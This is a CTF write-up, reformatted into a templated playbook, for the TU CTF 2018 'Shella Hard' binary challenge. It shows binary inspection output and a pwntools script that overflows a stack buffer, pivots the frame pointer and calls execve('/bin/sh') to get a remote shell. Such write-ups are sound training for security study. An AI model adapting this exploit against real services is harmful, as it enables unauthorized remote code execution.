# Shella Hard

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-937352E7DC46E1DB`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/shella-hard/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/shella-hard/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for Shella Hard.

## Concept

Reproduce the documented solution for Shella Hard and recover the flag.

## Objective

Reproduce the documented solution for Shella Hard and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, objdump, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
vagrant@amy:~/share/shella_hard$ file shella-hard
shella-hard: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=4bf12a273afc940e93699d77a19496b781e88246, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
vagrant@amy:~/share/shella_hard$ objdump -R shella-hard

shella-hard:     file format elf32-i386

DYNAMIC RELOCATION RECORDS
OFFSET   TYPE              VALUE
08049ffc R_386_GLOB_DAT    __gmon_start__
0804a00c R_386_JUMP_SLOT   read@GLIBC_2.0
0804a010 R_386_JUMP_SLOT   __libc_start_main@GLIBC_2.0
0804a014 R_386_JUMP_SLOT   execve@GLIBC_2.0
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./shella-hard')
p = remote('{target_ip}', 12345)

execve = 0x08048320
cmd = 0x8048500 # /bin/sh
stack = 0x0804a000 + 600 # rw- + stack space. it's
# crashing in ld.so for some reason if stack space is small
read_main = 0x08048443 # lea eax, ebp-0x10

payload = ''
payload += 'a' * 0x10
payload += p32(stack) # overwrites ebp
payload += p32(read_main)
payload += p32(100)

p.sendline(payload)

payload = ''
payload += 'a' * 0x10
payload += 'a' * 4
payload += p32(execve)
payload += 'a' * 4
payload += p32(cmd)
payload += p32(0x0)
payload += p32(0x0)

p.sendline(payload)
p.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/shella-hard/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/shella-hard/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
